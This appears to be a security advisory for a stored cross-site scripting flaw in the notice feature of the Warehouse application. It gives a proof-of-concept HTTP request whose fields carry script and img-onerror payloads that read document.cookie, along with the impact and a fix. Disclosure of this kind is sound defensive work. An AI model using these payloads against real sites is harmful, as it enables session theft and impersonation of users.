# Warehouse — Stored XSS in Notices (WH-VULN-006)

| Field | Value |
|-------|-------|
| Vendor | yeqifu |
| Product | Warehouse |
| Version | 0.0.1-SNAPSHOT |
| Type | Stored XSS |
| CWE | CWE-79 |
| Auth | Any logged-in user (often via WH-VULN-001) |

## Summary

Notice `title` / `content` are stored raw and injected with jQuery `.html()` on notice manager and desk pages.

## Code

`noticeManager.html`, `deskManager.html` — `.html(data.content)` / title concatenation.

## PoC

```http
POST /notice/addNotice HTTP/1.1
Host: TARGET
Content-Type: application/x-www-form-urlencoded
Cookie: JSESSIONID=VALID_SESSION
Connection: close

title=%3Cimg%20src%3Dx%20onerror%3Dalert(document.cookie)%3E&content=%3Cscript%3Ealert(1)%3C%2Fscript%3E
```

Trigger: open workbench `/sys/toDeskManager` and open the notice.

## Impact

Session theft / actions as the victim browser user.

## Fix

`.text()` or sanitize; encode on save; CSP.

## References

- `POC_VERIFICATION_REPORT.md` §6

## Evidence (auto-captured)

![WH-VULN-006-addNotice.png](./screenshots/WH-VULN-006-addNotice.png)

![WH-VULN-006-loadNoticeById.png](./screenshots/WH-VULN-006-loadNoticeById.png)
